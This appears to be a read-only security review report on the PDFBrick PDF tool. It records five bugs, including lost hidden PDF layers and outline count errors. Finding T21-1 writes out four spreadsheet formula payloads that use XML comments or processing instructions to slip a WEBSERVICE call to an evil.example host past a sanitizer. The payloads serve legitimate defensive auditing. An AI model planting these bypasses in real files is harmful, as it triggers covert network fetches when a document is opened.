# T21 top-up — PDFBrick 1.1 round-3 bug hunt

**Pin:** dev-1.1 @ `26b671a` (`26b671a4e6aef31578a428f130ca049a0b50cbf1`, local clone `~/workspace/pdfbrick-review/repo`, detached, clean — verified before starting and again before writing).
**Method:** re-read all landed round-3 tables (h1–h9, t1–t20, gate-round3.md) plus the prior-round exclusion set; hunted the T20 copier cluster neighborhood (`src/tools/organize/*`, `src/core/carry.ts`, `src/core/ops.ts`, `src/core/place.ts`, `src/core/pages-more.ts`, `src/core/pages-tools.ts`, `src/project/manifest.ts`, `src/tools/convert/office-to-pdf.ts`, `src/secure/clean.ts`), re-checked "checked and dropped" sections, and re-read `src-tauri/src/office.rs` end to end; ran the exact function logic in node with pdf-lib 1.17.1 (`/tmp/t21check`) where a claim could be tested. Read-only; nothing pushed, fixed, or filed.
**Result: 5 new — 0 C / 1 H / 0 M / 2 ML / 2 L.** One new High (a sanitizer bypass in the same class as T18-1), two Medium-Lows (the `/OCProperties` loss in the two `embedPages` paths T20-1 did not cover), two Lows (the `/AA` gap's third function, and the closed-Count undercount's second function).

## Findings

### T21-1 [H] XML comments / processing instructions inside `<f>` defeat the `offlineBook` formula strip — a WEBSERVICE formula survives — VERIFIED IN NODE
`src/tools/convert/office-to-pdf.ts:97-103` (`offlineBook`).

The strip regex requires the formula body to be entirely `[^<]*`:

```ts
out = out.replace(/<((?:\w+:)?f)\b([^<>]*[^<>/])?>([^<]*)<\/\1>/g, (whole, _n, attrs, f) => {
  if (!FETCHES.test(plain(f))) return whole; ...
```

A formula containing any `<` inside `<f>` never matches, so it is kept whole:

- `<f><!--x-->WEBSERVICE("http://evil.example/x")</f>` — comment before the call
- `<f>WEBSERVICE("http://evil.example/x")<!--x--></f>` — comment after the call
- `<f>WEBSERVICE("http://evi<!--x-->l.example/x")</f>` — comment splitting the URL
- `<f><?pi x?>WEBSERVICE("http://evil.example/x")</f>` — processing instruction

The shared-formula second pass (`:103`) has the same `[^<]*` shape (`>[^<]*<\/\1>`), so a shared formula written this way survives both passes. A conformant XML parser (Python `xml.etree`, verified) yields the live formula text `WEBSERVICE("http://evil.example/x")` in all four cases — the comment/PI is markup, not text, so the formula is a real, evaluable formula in the workbook that reaches conversion.

**Node verification** (`/tmp/t21check/verify-f-comment.mjs`, the exact `offlineBook` logic): a plain `<f>WEBSERVICE("http://evil.example/x")</f>` is stripped; all four comment/PI forms survive byte-identical. Python `xml.etree` confirms each surviving `<f>` parses to the live formula text.

**Severity:** same class as T18-1 (H) — sanitizer bypass, fetch on open via volatile WEBSERVICE. Nothing in `src-tauri/src/office.rs` disables calculation or volatile recalculation (it sets UpdateLinks=0, `AskToUpdateLinks=$false`, `AutomationSecurity=3`; the LibreOffice profile has no Calc recalc-mode setting), so no second layer stops this; see "office.rs re-check" below.

**Distinct from:** T18-1 (CDATA-wrapped `<f>`, a different spelling — `<![CDATA[…]]>` vs `<!--…-->`/`<?…?>` — and a different regex failure: CDATA breaks the `[^<]*` body match from the outside, comments/PIs break it from inside the body); T19-1 (Excel formulas outside `<f>`), T19-2 (ODF `table:formula`), T17-1/T19-3 (`.rels`); T20's drops mention RTF hex escapes and `.rels` prefixes, not comments/PIs in `<f>`.

### T21-2 [ML] Layout rebuilds (booklet, scale-to-paper, combine-to-one, poster, n-up) drop `/OCProperties` while OCG dicts and `/OC` marked content survive, so hidden layers become visible — VERIFIED IN NODE
`src/core/place.ts:92-96` (`embedShown`); callers: booklet and scale-to-paper (`src/core/pages-more.ts:42-81`), combine-to-one, poster, n-up (`src/tools/organize/n-up.ts:23`).

`embedShown` embeds each source page as a Form XObject (`out.embedPages(pages, boxes)`) into a fresh document and the callers draw it with `drawShown`. The OCG dictionaries ride along inside the embedded page's resources and the `/OC /OC1 BDC … EMC` marked content survives in the XObject's content stream — but no rebuild copies the source catalog's `/OCProperties`. Per PDF 32000 §8.11, with no `/OCProperties` a reader treats all OCGs as visible: a layer the author hid (draft, "do not print", redaction-adjacent) is shown in the rebuilt file. A hidden layer's content is also now baked into a page that never had it as a layer at all, so the reader cannot even re-hide it.

**Node verification** (`/tmp/t21check/verify-ocg-final.cjs`, pdf-lib 1.17.1): 1-page source with an OCG and a hidden-layer word in `/OC` marked content, run through the `embedPages` + `drawPage` shape — the output catalog has **no** `/OCProperties` (checked via `catalog.lookup`, not raw text, since pdf-lib writes the catalog into a compressed object stream); the hidden-layer word survives in 2 decompressed streams (the embedded XObject and the page content referencing it); the source catalog does have `/OCProperties` (control). The grayscale *picture* copy is NOT included: it renders pages to JPEG via PDFium, which honours OCG visibility, so hidden layers stay hidden there (reasoned, not verified live).

**Distinct from:** T20-1 — same catalog loss, different code path: T20-1 is the `copyPages` path (`carryAlong` in `carry.ts`, used by extract/split/merge); this is the `embedPages` rebuild path (`embedShown` in `place.ts`). Per the hunt's precedent (T19-7 vs T20-7, same loss in copy path vs rebuild path filed separately), filed separately. T18-2 is the copy-path untagging of the same family.

### T21-3 [ML] Overlay drops the overlay file's `/OCProperties`, so a hidden layer in the overlay becomes visible in the output — VERIFIED IN NODE
`src/core/pages-more.ts:102` (`overlay`).

`overlay` embeds the overlay file's pages into the base document (`const emb = await doc.embedPages(o.getPages())`) and draws them on the base pages. The base document keeps its own catalog (and its own `/OCProperties`, if any) — the overlay file's `/OCProperties` is never carried. The overlay page's OCG dicts and `/OC` marked content ride along in the embedded Form XObject, so a layer hidden in the overlay (e.g. a draft watermark or an internal-only note on a letterhead) is drawn visibly on every overlaid page, with no way for the reader to re-hide it.

**Node verification** (`/tmp/t21check/verify-ocg-final.cjs`, pdf-lib 1.17.1): overlay file with an OCG and a hidden-layer word in `/OC` marked content, embedded into a base doc via the `embedPages` + `drawPage` shape — the output catalog has **no** `/OCProperties` (checked via `catalog.lookup`); the hidden-layer word survives in 2 decompressed streams; the overlay source catalog does have `/OCProperties` (control).

**Distinct from:** T21-2 — same defect class, different function and trigger: T21-2 is the rebuild path where the *source document's own* layers are lost; this is `overlay`, where the *overlay file's* layers are lost while the base document's catalog is untouched. T20-1 is the `copyPages` path; neither covers `overlay`.

### T21-4 [L] `projectPdf`'s `destReader` ignores `/AA` GoTo links, so they keep a dead destination and retain a stray page copy — VERIFIED IN NODE
`src/project/manifest.ts:243-274` (`destReader`, used by `projectPdf` `:163-197` and `readOutline` `:272`).

`destReader` reads only `/Dest` and `/A` (`S` == `/GoTo`):

```ts
let d: unknown = it.lookup(PDFName.of('Dest')), goTo = !!d;
if (!d) { const a = it.lookup(PDFName.of('A')); if (a instanceof PDFDict && a.lookup(PDFName.of('S'))?.toString() === '/GoTo') { d = a.lookup(PDFName.of('D')); goTo = true; } }
```

A link whose GoTo lives in `/AA` (e.g. `/AA /U` mouse-up, the usual place for a link action a tool writes when the annotation also carries another trigger) returns `goTo: false`, so `projectPdf` does not strip it before `copyPages`. The copier then brings the destination page along as a stray copy (it walks the annotation dict including `/AA`), the link points at the stray copy — dead, since the stray is not in the page tree — and the stray page is retained in the file. This path runs no `fixPageRefs` afterwards, so nothing repairs it.

**Node verification** (`/tmp/t21check/verify-aa.cjs`, pdf-lib 1.17.1): 2-page source, page 1 link with GoTo in `/AA /U` targeting page 2, run through the `copyPages` shape — the output's `/AA` destination still points at ref `6 0 R` (the stray copy) while the real page 2 is `10 0 R`; the link is dead and the stray is retained.

**Distinct from:** T17-11 (`fixPageRefs` `/AA` gap) and T20-5 (`placeLinks` `/AA` gap) — third function with the same `/AA` gap, and the consequence differs: here no `fixPageRefs` runs at all, so the stray page is retained as well as the link being dead. `destReader` DOES handle dict-form destinations (`if (d instanceof PDFDict) d = d.lookup(PDFName.of('D'))`, `:271`), so no dict-form finding here; the numeric form is already T14-6.

### T21-5 [L] Manifest `writeOutline` undercounts `Count` for a closed bookmark with grandchildren — CHECKED IN CODE
`src/project/manifest.ts:316-340` (`writeOutline`, `build`).

`build()` counts only the items in the list it was given:

```ts
const k = build(m.kids, refs[i]);
if (k.first) { d.set(PDFName.of('First'), k.first); d.set(PDFName.of('Last'), k.last!); d.set(PDFName.of('Count'), PDFNumber.of(-k.count)); }
ctx.assign(refs[i], d);
count += 1;
```

`count += 1` per direct child only, so a parent's `Count` is set to `-k.count` where `k.count` is the direct-children count, not all descendants. Per PDF 32000-1 §12.3.3 a closed item's `Count` must be the negative of the total number of descendants at all levels. A project PDF whose contents have a 3-level bookmark tree therefore writes every closed parent with too small a magnitude: a reader that trusts `Count` to size the outline (or to decide how many entries to collapse/expand) miscounts the subtree. The outline still opens; the count is wrong.

**Distinct from:** T15-4 — same defect, different function: T15-4 is `writeOutline` in `src/core/carry.ts:86-104` (used by extract/split/merge/grayscale); this is the separate `writeOutline` in `src/project/manifest.ts:316` (used by the project-PDF join). Per the hunt's per-function precedent (T17-3 vs T17-9), filed separately.

## office.rs re-check (no High overturned)

Re-read `src-tauri/src/office.rs` end to end. T20's assessment stands unchanged:

- MS Excel path sets `Workbooks.Open(..., 0, $true)` (UpdateLinks=0), `AskToUpdateLinks=$false`, `EnableEvents=$false`, `AutomationSecurity=3`; Word sets `UpdateLinksAtOpen/AtPrint=$false`, `UpdateFieldsAtPrint=$false`; PowerPoint `PPT_UNLINK` deletes linked pictures/objects (types 10/11, placeholders, groups, masters/layouts/notes); LibreOffice path uses a throwaway profile with Writer Link=2 / Calc Link=1 ("never"), Field=false, macros disabled, `DisableActiveContent`, `BlockUntrustedRefererLinks` (explicitly "best effort").
- Nothing in it disables calculation or volatile recalculation, so the WEBSERVICE Highs (T18-1, T19-1, T19-2) and the new T21-1 stand unchanged. The `.rels` Highs (T17-1, T19-3) keep the documented second layer whose draw-time effectiveness needs a Windows run (attached-template rel type plausibly still survives; linked picture with no cached data arguably still fetched at export — unestablished, do not downgrade). T19-4 stands.
- No new evidence to change any High's severity. `ps_quote` doubles curly quotes but the paths it quotes (`input.{ext}`, `input.pdf` in the temp dir) are app-constructed with fixed names, so its newline handling is moot — not a finding.

## Checked and dropped (not findings)

- **`destReader` dict-form destinations** — handled: `manifest.ts:271` resolves `d.lookup(PDFName.of('D'))` when the destination is a dict. No finding (numeric form already T14-6).
- **Grayscale picture copy and OCGs** — renders pages to JPEG via PDFium, which honours OCG visibility; hidden layers stay hidden. Not filed (reasoned, not verified live).
- **Secure Export OCG handling** — deliberate and thorough: `src/secure/clean.ts:188-244` (`hiddenLayers`, `isHidden` with `/VE`/`/P` evaluation) empties hidden XObjects, removes hidden annotations, strips hidden marked content from page and Form XObject streams, and only then deletes `/OCProperties` (`:458`). No finding.
- **`darkCopy` / `bakeAnnotations`** — in-place edit, catalog kept, so no `/OCProperties` loss; annotations whose appearance cannot be drawn are kept, not lost. No finding.
- **`pages-tools.ts`** (`fillForm`, `addFields`, `findBlanks`, `stamp`, `darkCopy`, `cropTo`, `addToc`, `countText`) — read end to end, no new finding. `addToc` rotation is already T17-7; `fillForm` `/AP` orphan is T20-13; `cropTo` skipping a near-whole-page box is a deliberate no-op.
- **All `copyPages`/`embedPages` entry points** — grepped: 11 `copyPages` sites and 3 `embedPages` sites; every one is covered by T20-1/T20-7/T20-14–19, T21-2, T21-3, or the print-only path (`src/print/build.ts`, not a saved PDF).

## Drop re-check

Re-read the "checked and dropped" sections of t1–t20. Prior hunters T4/T5/T6 already re-verified the earlier drops; T20 overturned two T14 drops and a T16 drop's reasoning (filed as T20-14/15/16/17), and T19 overturned T18's prefixed-`.rels` drop. No further wrongly dropped item surfaced a new finding in this sweep — the remaining drops are in areas (Terminal, Research Board, Web Studio, notebooks) already re-checked by T4–T6, or are explicitly theoretical/unverifiable-from-code items whose reasoning still holds.

## Other files read end-to-end

`src/core/carry.ts`, `src/core/ops.ts`, `src/core/place.ts`, `src/core/pages-more.ts`, `src/core/pages-tools.ts`, `src/project/manifest.ts` (lines 160–360: `projectPdf`, `destReader`, `readOutline`, `readAttachments`, `writeOutline`), `src/tools/convert/office-to-pdf.ts`, `src/tools/organize/split-bookmarks.ts`, `src/tools/organize/n-up.ts`, `src-tauri/src/office.rs`, `src/secure/clean.ts` (lines 180–470: OCG handling).

## Areas covered this sweep

- T20 copier-cluster neighborhood: every `copyPages`/`embedPages` entry point; `/OCProperties` loss in the copy path (T20-1, stands) vs the two `embedPages` paths (new: T21-2, T21-3); `/AA` gap across the third function (new: T21-4); closed-Count undercount in the second `writeOutline` (new: T21-5).
- Office sanitizers: `offlineBook` regexes re-tested in node against comment/PI spellings (new: T21-1); `office.rs` second layer re-read end to end (no High overturned).
- Secure Export OCG handling, `pages-tools.ts`, and the remaining "checked and dropped" sections — no new findings.
- Node verification scripts: `/tmp/t21check/verify-f-comment.mjs`, `/tmp/t21check/verify-ocg-final.cjs`, `/tmp/t21check/verify-aa.cjs` (pdf-lib 1.17.1 from `/tmp/t20check/node_modules`).
